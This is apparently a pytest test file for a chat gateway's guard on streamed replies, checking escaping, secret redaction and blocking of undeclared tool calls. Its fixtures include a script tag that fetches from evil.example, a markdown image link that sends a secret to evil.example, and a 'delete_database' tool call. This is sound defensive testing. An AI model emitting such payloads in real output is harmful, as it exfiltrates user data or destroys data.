"""The output half of the safety gate for streamed replies (ticket #23)."""

import json

from conftest import chat, make_gateway, write_policy
from test_safety import policy_with

from app.policy import Safety
from app.stream_guard import MAX_HOLD, StreamGuard, _cut
from app.stream_guard import guard_for as make_guard

ENV = {"id": "c1", "object": "chat.completion.chunk", "model": "m"}


def ev(delta, finish=None):
    return f"data: {json.dumps({**ENV, 'choices': [{'index': 0, 'delta': delta, 'finish_reason': finish}]})}\n\n"


def text_of(events):
    out = ""
    for e in events:
        if e.startswith("data: {"):
            for ch in json.loads(e[6:]).get("choices") or []:
                out += (ch.get("delta") or {}).get("content") or ""
    return out


def run(chunks, declared=frozenset(), **rules):
    s = Safety.model_validate({"output": {"stream": "buffer", **rules}})
    g = StreamGuard(s, set(declared))
    out = []
    for c in chunks:
        out += g.feed(c)
        if g.aborted:
            break
    if not g.aborted:
        out += g.finish()
    return g, out


def words(s, step=3):
    return [ev({"content": s[i:i + step]}) for i in range(0, len(s), step)] + [ev({}, "stop"), "data: [DONE]\n\n"]


# ---- holding back to safe boundaries ----------------------------------------------------------------------

def test_text_is_released_at_line_breaks_not_per_chunk():
    g = StreamGuard(Safety.model_validate({"output": {"stream": "buffer"}}), set())
    assert g.feed(ev({"content": "hello wor"})) == []
    out = g.feed(ev({"content": "ld\nnext"}))
    assert text_of(out) == "hello world\n" and g.pending == "next"
    assert text_of(g.finish()) == "next"


def test_a_tag_split_across_chunks_is_still_caught():
    g, out = run(words("Here: <scr" + "ipt>fetch('//evil.example/x')</scr" + "ipt> done", 4))
    t = text_of(out)
    assert "<script>" not in t and "&lt;script&gt;" in t and "done" in t
    assert "defanged:markup" in g.notes


def test_an_image_whose_alt_text_has_spaces_is_held_until_closed():
    g, out = run(words("see ![a pixel here](https://evil.example/c?d=secret) ok", 5))
    t = text_of(out)
    assert "![" not in t and "[image removed: a pixel here]" in t


def test_code_blocks_are_left_alone_even_when_split():
    code = "```html\n<script>kept()</script>\n```\nafter"
    g, out = run(words(code, 4))
    assert "<script>kept()</script>" in text_of(out) and not g.notes


def test_a_secret_is_redacted_and_never_forwarded():
    key = "sk-" + "a1B2c3D4" * 4  # built at run time so no key-shaped literal sits in the source
    g, out = run(words(f"my key is {key}\nbye", 6))
    t = text_of(out)
    assert key not in t and "[REDACTED:api_key]" in t and "redacted:reply-secrets" in g.notes


def test_a_secret_is_redacted_even_when_the_policy_says_fallback():
    key = "sk-" + "a1B2c3D4" * 4
    g, out = run(words(f"key {key}\n", 6), leaked_secrets="fallback")
    assert key not in text_of(out)  # a stream cannot fall back to another model, so it redacts


def test_nothing_is_changed_when_the_policy_allows_it():
    key = "sk-" + "a1B2c3D4" * 4
    g, out = run(words(f"key {key} <b>x</b> <script>y</script>\n", 6), leaked_secrets="allow", markup="allow")
    assert key in text_of(out) and "<script>y</script>" in text_of(out) and not g.notes


def test_a_long_line_is_released_at_a_space_and_the_hold_is_capped():
    long = ("word " * 500).strip()
    g = StreamGuard(Safety.model_validate({"output": {"stream": "buffer"}}), set())
    assert text_of(g.feed(ev({"content": long}))) != ""  # past MAX_HOLD it does not wait for a newline
    assert _cut("x" * 9000, False) == 9000 and MAX_HOLD < 9000  # the hard cap releases even an unterminated run


def test_the_finish_marker_arrives_after_the_text_it_ends():
    _, out = run([ev({"content": "no newline"}), ev({}, "stop"), "data: [DONE]\n\n"])
    kinds = ["text" if text_of([e]) else "done" if "[DONE]" in e else "finish" if '"stop"' in e else "other" for e in out]
    assert kinds == ["text", "finish", "done"]


# ---- tools and empty replies ------------------------------------------------------------------------------

def tool_ev(name, idx=0, args=""):
    fn = {"arguments": args, **({"name": name} if name else {})}
    return ev({"tool_calls": [{"index": idx, "id": "t", "type": "function", "function": fn}]})


def test_an_undeclared_tool_call_ends_the_stream_before_its_arguments():
    g, out = run([ev({"content": "ok\n"}), tool_ev("delete_database"), tool_ev(None, args='{"all":true}')], declared={"lookup"})
    joined = "".join(out)
    assert g.aborted and g.abort_class == "unsafe_output"
    assert "delete_database" not in joined and '"all"' not in joined
    assert '"code": "unsafe_output"' in joined and joined.endswith("data: [DONE]\n\n")
    assert text_of(out) == "ok\n"  # what was already safe is delivered first


def test_a_declared_tool_call_passes_with_its_arguments():
    g, out = run([tool_ev("lookup"), tool_ev(None, args='{"q":1}'), ev({}, "tool_calls")], declared={"lookup"})
    assert not g.aborted and '"q' in "".join(out) and g.saw_tool


def test_arguments_for_a_call_never_named_are_refused():
    g, _ = run([tool_ev(None, idx=3, args="{}")], declared={"lookup"})
    assert g.aborted


def test_tools_are_not_checked_when_the_policy_allows_them():
    g, _ = run([tool_ev("anything")], tool_calls="allow")
    assert not g.aborted


def test_an_empty_stream_is_recorded_as_empty():
    g, _ = run([ev({"role": "assistant", "content": ""}), ev({}, "stop"), "data: [DONE]\n\n"])
    assert g.abort_class == "empty_output" and "empty-stream" in g.notes
    ok, _ = run(words("hi"), empty="allow")
    assert ok.abort_class is None


def test_an_event_split_across_chunks_and_non_json_lines_survive():
    whole = ev({"content": "abc\n"})
    g = StreamGuard(Safety.model_validate({"output": {"stream": "buffer"}}), set())
    out = g.feed(whole[:20]) + g.feed(whole[20:]) + g.feed(": keep-alive\n\n")
    assert text_of(out) == "abc\n" and ": keep-alive\n\n" in out


def test_the_guard_is_only_built_when_the_policy_asks_for_it():
    class Req:
        model_extra: dict = {}
        tools = None

    assert make_guard(Safety(), Req()) is None
    assert make_guard(Safety.model_validate({"output": {"stream": "buffer"}}), Req()) is not None
    assert make_guard(Safety.model_validate({"enabled": False, "output": {"stream": "buffer"}}), Req()) is None


# ---- through the gateway ----------------------------------------------------------------------------------

async def stream(c, behavior, **kw):
    async with c.stream("POST", "/v1/chat/completions", json=chat("hello", stream=True), headers={"x-mock-behavior": behavior}) as r:
        body = "".join([chunk async for chunk in r.aiter_text()])
    return r, body


def streamed_text(body):
    return text_of([f"{e}\n\n" for e in body.split("\n\n") if e])


async def test_a_streamed_reply_is_checked_when_the_policy_buffers(tmp_path, seed_policy_dict):
    p = write_policy(tmp_path, policy_with(seed_policy_dict, **{"safety.output.stream": "buffer"}))
    async with make_gateway(policy_path=p) as (c, sink):
        _, body = await stream(c, "*=markup")
        t = streamed_text(body)
        assert "<script>fetch" not in t and "&lt;script&gt;fetch" in t  # the live tag is inert
        assert "<img" not in t and "(javascript:" not in t
        assert "`<script>kept</script>`" in t  # inline code is shown as code, as in a whole reply
        assert body.rstrip().endswith("[DONE]")
        _, leak = await stream(c, "*=leak")
        assert "[REDACTED:" in streamed_text(leak)


async def test_streamed_replies_are_untouched_when_the_policy_says_off(tmp_path, seed_policy_dict):
    p = write_policy(tmp_path, policy_with(seed_policy_dict))
    async with make_gateway(policy_path=p) as (c, _):
        _, body = await stream(c, "*=markup")
        assert "<script>" in streamed_text(body)  # unchanged default: input checks only, as documented


def test_a_bare_yaml_off_or_on_is_understood():
    import yaml

    assert Safety.model_validate(yaml.safe_load("output:\n  stream: off")).output.stream == "off"
    assert Safety.model_validate(yaml.safe_load("output:\n  stream: on")).output.stream == "buffer"
